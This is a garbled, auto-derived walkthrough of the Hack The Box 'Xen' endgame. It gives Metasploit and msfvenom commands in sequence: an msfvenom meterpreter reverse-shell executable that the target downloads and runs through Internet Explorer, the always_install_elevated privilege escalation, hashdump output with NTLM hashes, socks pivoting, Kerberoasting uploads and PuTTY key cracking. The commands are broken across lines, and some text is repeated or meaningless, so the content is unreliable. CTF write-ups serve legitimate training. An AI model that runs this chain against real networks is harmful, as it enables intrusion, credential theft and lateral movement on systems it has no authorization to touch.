# 1/28

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E5D578FFDB671ECC`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/endgames/Retired/Xen.pdf
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/endgames/Retired/Xen.pdf
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** CTF 11
**Difficulty:** 

## Description

======================= https://{target_ip} is redirected to https://humongousretail.com. I added that to my hosts ﬁ le

## Concept

======================= https://{target_ip} is redirected to https://humongousretail.com. I added that to my hosts ﬁ le

## Objective

Reproduce the documented solution for 1/28 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- SMTP ENUMERATION
- DNS : {target_ip}
- 9/28
- Flag3

## Tools

ffuf, netcat, python, file, wireshark, tcpdump, hashcat, john, git, smbclient, impacket, evil-winrm

## Phases

### enumeration: SMTP ENUMERATION

I had found 4 addresses; sales@humongousretail.com it@humongousretail.com marketing@humongousretail.com legal@humongousretail.com

**Expected:** smtp-user-enum -M RCPT -U
/
usr
/
share
/
SecLists
/
Usernames
/
xato-net-10-million-usernames.txt -D
humongousretail.com -t {target_ip}

### analysis: DNS : {target_ip}

Create an msfvenom payload to execute to gain shells from the 3 desktops. We will use these for pivoting. Download and run the malicious ﬁ le in the target machine using Internet Explorer

```python
# Start http server to downlad the payload from
systemctl start apache2
```

**Expected:** # Create payload
msfvenom --platform windows -p windows
/
meterpreter
/
reverse_tcp LHOST={target_ip} LPORT=8089 -f exe
rev8089.exe

### analysis: 9/28

[+] {target_ip} - exploit/windows/local/ms15_051_client_copy_image: The target appears to be vulnerable. [+] {target_ip} - exploit/windows/local/ms16_032_secondary_logon_handle_privesc: The service is running, but could not be validated. VDESKTOP1 with pmorgan has the following possible exploits [+] {target_ip} - exploit/windows/local/always_install_elevated: The target is vulnerable. [+] {target_ip} - exploit/windows/local/bypassuac_eventvwr: The target appears to be vulnerable. [+] {target_ip}

**Expected:** use exploit
/
windows
/
local
/
always_install_elevated
set
SESSION 1
set
payload windows
/
meterpreter
/
reverse_tcp
set
LHOST {target_ip}
set
LPORT 4444
run
...
use post
/
windows
/
gather
/
smart_hashdump
set
SESSION 4
# or whatever sessions is VDESKTOP3
set
-g WORKSPACE Xen
run
...
# RESULTS
[+] Administrator
:
500
:
aad3b435b51404eeaad3b435b51404ee
:
45a45c8b559cef5018f67e39875e5511
:::
[+] ctx_cpsvcuser
:
1000
:
aad3b435b51404eeaad3b435b51404ee
:
a7fe1855fa5bd008f99f6f1bddffe20a
:::
[+] backdoor
:
1003
:
aad3b435b51404eeaad3b435b51404ee
:
2b576acbe6bcfda7294d6bd18041b8fe
:::
...
use post
/
windows
/
gather
/
hashdump
set
SESSION 6
set
WORKSPACE Xen
run
...
sesssions -i 4
shell
type
C
:
\U
sers
\A
dministrator
\D
esktop
\f
lag.txt
#RESULTS
XEN
{
7ru573d_1n574ll3r5
}

### flag_recovery: Flag3

Run autoroute so we can use these machines as a pivot. Now that we have the route we can set up a socks proxy I next performed a pingsweep and found the below targets

**Expected:** use post
/
multi
/
manage
/
autoroute
set
SESSION 1
run
...
use auxiliary
/
server
/
socks4a
set
SRVHOST 0.0.0.0
run -J
...
# Be sure to set the proxies parameter for future metasploit modules
set
-g Proxies socks4
:
127.0.0.1
:
1080

### analysis: DC {target_ip}

Citrix {target_ip} Netscaler {target_ip} I am going to try some Kerberoasting Upload the tools to the machine and then open powershell Next I went to the directories where I uploaded the ﬁ les and ran the GetUserSPNs.ps1 to ﬁ nd possible targets

**Expected:** # Upload invoke-kerberoasting
upload
/
opt
/
Kerberoast
/
Invoke-Kerberoast.ps1 C
:
\\
Windows
\\
System32
\\
spool
\\
drivers
\\
color
\\
Invoke-
kerberoast.ps1
...
# Upload SPN Enum
upload
/
opt
/
Kerberoast
/
kerberoast
/
GetUserSPNs.ps1 C
:
\\
Windows
\\
System32
\\
spool
\\
drivers
\\
color
\
\
GetUserSPNs.ps1
...
# Enter PowerShell shell
load powershell
powershell_shell

### flag_recovery: Flag4

The private.ppk key is a Putty SSH key. It is password protected which means we need to crack the keys password. This can be done by converting the key to john format before cracking it We need to make our own password list as all of mine had failed.

**Expected:** putty2john private.ppk > private.hash

### analysis: PASSWORD: <REDACTED_SECRET>

Now we want to convert the ppk ﬁ le to something we can use Private SSH Key

**Expected:** puttygen private.ppk -O private-openssh -o id_rsa
=-09876567890-=-

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/endgames/Retired/Xen.pdf`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/endgames/Retired/Xen.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
